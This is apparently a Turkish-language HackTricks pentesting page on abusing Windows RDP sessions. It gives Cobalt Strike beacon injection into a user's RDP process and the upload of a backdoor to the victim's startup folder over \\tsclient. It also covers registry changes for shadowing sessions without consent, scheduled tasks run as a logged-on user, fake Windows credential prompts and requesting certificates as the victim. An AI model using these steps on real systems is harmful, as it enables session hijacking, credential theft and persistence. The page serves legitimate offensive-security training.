# <span class="translation-source-anchor" id="rdp-oturumlarının-kötüye-kullanımı"></span><span class="translation-source-anchor" id="rdp-sessions-abuse"></span>RDP Oturumlarının Kötüye Kullanılması

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="rdp-process-injection"></span>RDP Sürecine Enjeksiyon

**Dış grubun** mevcut etki alanındaki bir **bilgisayara** **RDP erişimi** varsa, bu bilgisayarı ele geçiren bir saldırgan, grubun bir üyesinin bağlanmasını bekleyebilir.

Kullanıcı RDP üzerinden bağlandıktan sonra, **saldırgan o kullanıcının oturumuna geçiş yapabilir** ve kullanıcının dış etki alanındaki yetkilerini kötüye kullanabilir.

```bash
# Supposing the group "External Users" has RDP access in the current domain
## Find which computers they can access
## The easiest way would be with bloodhound, but you could also run:
Get-DomainGPOUserLocalGroupMapping -Identity "External Users" -LocalGroup "Remote Desktop Users" | select -expand ComputerName
#or
Find-DomainLocalGroupMember -GroupName "Remote Desktop Users" | select -expand ComputerName

# Then, compromise the listed machines, and wait til someone from the external domain logs in:
net logons
Logged on users at \\localhost:
EXT\super.admin

# With cobalt strike you could just inject a beacon inside of the RDP process
beacon> ps
 PID   PPID  Name                         Arch  Session     User
 ---   ----  ----                         ----  -------     -----
 ...
 4960  1012  rdpclip.exe                  x64   3           EXT\super.admin

beacon> inject 4960 x64 tcp-local
## From that beacon you can just run powerview modules interacting with the external domain as that user
```

**Diğer araçlarla oturum çalmanın başka yollarına** [**bu sayfadan**](../../network-services-pentesting/pentesting-rdp.md#session-stealing) göz atın.

## <span class="translation-source-anchor" id="cross-session-authentication-relay"></span>Oturumlar Arası Kimlik Doğrulama Relay’i

Aynı makinede düşük yetkili bir shell erişiminiz varsa, başka bir etki alanı kullanıcısına ait **etkin bir konsol veya RDP oturumu** da değerlendirilmesi gereken bir ipucudur. DCOM’un oturumlar arası etkinleştirme özelliği, söz konusu etkileşimli oturumdaki uygun bir COM sunucusunun kimlik doğrulaması yapmasını sağlayabilir; RemotePotato0 veya KrbRelay gibi araçlar da bu kimlik doğrulamasını yakalayabilir veya relay edebilir. Oturum açmış kullanıcının etki alanı yöneticisi olması gerekmez: gMSA tarafından yönetilen bir parolayı okuma izni gibi dar kapsamlı bir dizin yetkisi, sonraki bir pivot için yeterli olabilir.<sup>[[6]](#references)[[7]](#references)[[9]](#references)</sup>

Oturum kimliğini ve kullanıcı kimliğini `query user`, `qwinsta` veya mevcut winPEAS oturum envanterinden belirleyerek başlayın. Bunları bir relay yolunun kanıtı olarak değil, **adaylar** olarak değerlendirin. COM sınıfı, bu sınıfın impersonation ve kimlik doğrulama düzeyleri, oturuma erişilebilirlik, güvenlik duvarı/OXID yönlendirmesi, hedef protokolün korumaları ve oturum açmış kullanıcının etkin yetkileri önemlidir. KrbRelay, oturumlar arası LDAP, HTTP, SMB ve NTLM örneklerini belgelendirir; ancak bu yollar sürüme ve yapılandırmaya bağlıdır. LDAP channel binding de hedef tarafında relay’e karşı bir engeldir. Özellikle RemotePotato0 projesi, özgün RPC-to-LDAP exploit senaryosunun 2022’de düzeltildiğini belirtir; yalnızca görünür bir oturumdan LDAP relay’inin başarılı olacağı sonucunu çıkarmayın.<sup>[[6]](#references)[[7]](#references)[[8]](#references)[[10]](#references)</sup>

## RDPInception

Bir kullanıcı, bir **saldırganın** kendisini **beklediği** bir makineye **RDP üzerinden bağlanırsa**, saldırgan **kullanıcının RDP oturumuna bir beacon enjekte edebilir** ve **kurban RDP ile bağlanırken sürücüsünü bağladıysa**, **saldırgan bu sürücüye erişebilir**.

Bu durumda, **başlangıç klasörüne** bir **backdoor** yazarak **kurbanın** **asıl bilgisayarını** kolayca **ele geçirebilirsiniz**.

```bash
# Wait til someone logs in:
net logons
Logged on users at \\localhost:
EXT\super.admin

# With cobalt strike you could just inject a beacon inside of the RDP process
beacon> ps
 PID   PPID  Name                         Arch  Session     User
 ---   ----  ----                         ----  -------     -----
 ...
 4960  1012  rdpclip.exe                  x64   3           EXT\super.admin

beacon> inject 4960 x64 tcp-local

# There's a UNC path called tsclient which has a mount point for every drive that is being shared over RDP.
## \\tsclient\c is the C: drive on the origin machine of the RDP session
beacon> ls \\tsclient\c

 Size     Type    Last Modified         Name
 ----     ----    -------------         ----
          dir     02/10/2021 04:11:30   $Recycle.Bin
          dir     02/10/2021 03:23:44   Boot
          dir     02/20/2021 10:15:23   Config.Msi
          dir     10/18/2016 01:59:39   Documents and Settings
          [...]

# Upload backdoor to startup folder
beacon> cd \\tsclient\c\Users\<username>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup
beacon> upload C:\Payloads\pivot.exe
```

## Shadow RDP

Kurbanın zaten **etkin bir RDP oturumu** bulunan bir host üzerinde **yerel yönetici** iseniz, **parolayı çalmadan veya LSASS dökümü almadan o masaüstünü görüntüleyebilir/kontrol edebilirsiniz**.<sup>[[1]](#references)</sup>

Bu, aşağıdaki konumda saklanan **Remote Desktop Services shadowing** ilkesine bağlıdır:<sup>[[2]](#references)</sup><sup>[[3]](#references)</sup>

```text
HKLM\Software\Policies\Microsoft\Windows NT\Terminal Services\Shadow
```

İlgi çekici değerler:

- `0`: Devre dışı
- `1`: `EnableInputNotify` (kontrol, kullanıcı onayı gerekli)
- `2`: `EnableInputNoNotify` (kontrol, **kullanıcı onayı gerekli değil**)
- `3`: `EnableNoInputNotify` (yalnızca görüntüleme, kullanıcı onayı gerekli)
- `4`: `EnableNoInputNoNotify` (yalnızca görüntüleme, **kullanıcı onayı gerekli değil**)

```cmd
:: Check the policy
reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services" /v Shadow

:: Enable interaction without consent
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services" /v Shadow /t REG_DWORD /d 2 /f

:: Enumerate sessions and shadow the target one
quser /server:<HOST>
mstsc /v:<HOST> /shadow:<SESSION_ID> /control /noconsentprompt /prompt
```

Bu, özellikle RDP üzerinden bağlanan ayrıcalıklı bir kullanıcı kilidi açık bir masaüstü, KeePass oturumu, MMC konsolu, tarayıcı oturumu veya yönetici kabuğu açık bıraktığında kullanışlıdır.

## <span class="translation-source-anchor" id="scheduled-tasks-as-logged-on-user"></span>Oturum Açmış Kullanıcı Olarak Zamanlanmış Görevler

**Yerel yöneticiyseniz** ve hedef kullanıcı **o anda oturum açmışsa**, Task Scheduler kodu **o kullanıcının parolasına gerek duymadan onun kimliğiyle** başlatabilir.<sup>[[1]](#references)</sup><sup>[[4]](#references)</sup>

Bu, kurbanın mevcut oturum açma oturumunu kod çalıştırmak için kullanılabilecek bir imkâna dönüştürür:

```cmd
schtasks /create /S <HOST> /RU "<DOMAIN\\user>" /SC ONCE /ST 00:00 /TN "Updater" /TR "cmd.exe /c whoami > C:\\Windows\\Temp\\whoami.txt"
schtasks /run /S <HOST> /TN "Updater"
```

Notlar:

- Kullanıcı **oturum açmamışsa**, Windows genellikle kullanıcının kimliğiyle çalışan bir görev oluşturmak için parolasını ister.
- Kullanıcı **oturum açmışsa**, görev mevcut oturum açma bağlamını yeniden kullanabilir.
- Bu, LSASS'e dokunmadan kurbanın oturumunda GUI işlemleri yürütmenin veya çalıştırılabilir dosyalar başlatmanın pratik bir yoludur.

## <span class="translation-source-anchor" id="kurban-oturumundan-credui-prompt-abuse"></span><span class="translation-source-anchor" id="credui-prompt-abuse-from-the-victim-session"></span>Kurban Oturumundan CredUI İstemi İstismarı

**Kurbanın etkileşimli masaüstünde** kod çalıştırabildiğinizde (örneğin **Shadow RDP** veya **o kullanıcı olarak çalışan zamanlanmış bir görev** aracılığıyla), CredUI API'lerini kullanarak **gerçek bir Windows kimlik bilgisi istemi** görüntüleyebilir ve kurbanın girdiği kimlik bilgilerini ele geçirebilirsiniz.<sup>[[1]](#references)</sup>

İlgili API'ler:

- `CredUIPromptForWindowsCredentials`
- `CredUnPackAuthenticationBuffer`

Tipik işleyiş:

1. Kurbanın oturumunda bir çalıştırılabilir dosya başlatın.
2. Geçerli etki alanının görsel kimliğiyle uyumlu bir etki alanı kimlik doğrulama istemi görüntüleyin.
3. Döndürülen kimlik doğrulama tamponundaki bilgileri çıkarın.
4. Sağlanan kimlik bilgilerini doğrulayın ve isteğe bağlı olarak geçerli kimlik bilgileri girilene kadar istemi yeniden gösterin.

Bu yöntem, istem sahte bir HTML formu yerine standart Windows API'leri tarafından oluşturulduğu için **ana makine üzerinde kimlik avı** açısından kullanışlıdır.

## <span class="translation-source-anchor" id="kurbanın-bağlamında-pfx-isteme"></span><span class="translation-source-anchor" id="requesting-a-pfx-in-the-victim-context"></span>Kurban Bağlamında PFX Talep Etme

Aynı **kullanıcı olarak çalışan zamanlanmış görev** yöntemi, **oturum açmış kurban olarak bir sertifika/PFX** talep etmek için kullanılabilir. Bu sertifika daha sonra o kullanıcı olarak **AD kimlik doğrulaması** için kullanılabilir; böylece parola çalmaya hiç gerek kalmaz.<sup>[[1]](#references)</sup><sup>[[5]](#references)</sup>

Genel işleyiş:

1. Kurbanın oturum açmış olduğu bir ana makinede **yerel yönetici yetkisi** elde edin.
2. Bir **zamanlanmış görev** kullanarak sertifika kaydı ve dışa aktarma işlemlerini kurban olarak yürütün.
3. Elde edilen **PFX** dosyasını dışa aktarın.
4. PFX dosyasını PKINIT / sertifika tabanlı AD kimlik doğrulaması için kullanın.

Sonraki istismar adımları için AD CS sayfalarına bakın:

{{#ref}}
ad-certificates/account-persistence.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [SensePost - Düz ağlardan katmanlama modelleriyle kilitlenmiş etki alanlarına](https://sensepost.com/blog/2026/from-flat-networks-to-locked-up-domains-with-tiering-models/)
- [2] [Microsoft Learn – `mstsc` gölge oturum seçenekleri](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/mstsc)
- [3] [NetExec - Shadow RDP eklentisi PR #465](https://github.com/Pennyw0rth/NetExec/pull/465)
- [4] [NetExec - schtask_as modülü](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/schtask_as.py)
- [5] [NetExec - Zamanlanmış görev aracılığıyla PFX talep etme PR #908](https://github.com/Pennyw0rth/NetExec/pull/908)
- [6] [RemotePotato0 - oturumlar arası DCOM etkinleştirmesi ve mevcut sınırlamalar](https://github.com/antonioCoco/RemotePotato0)
- [7] [KrbRelay - oturumlar arası relay örnekleri ve CLSID gereksinimleri](https://github.com/cube0x0/KrbRelay)
- [8] [Microsoft - query session komutu](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/query-session)
- [9] [Microsoft - ms-DS-GroupMSAMembership özniteliği](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [10] [Microsoft - LDAP kanal bağlama ve relay koruması](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding)

{{#include ../../banners/hacktricks-training.md}}
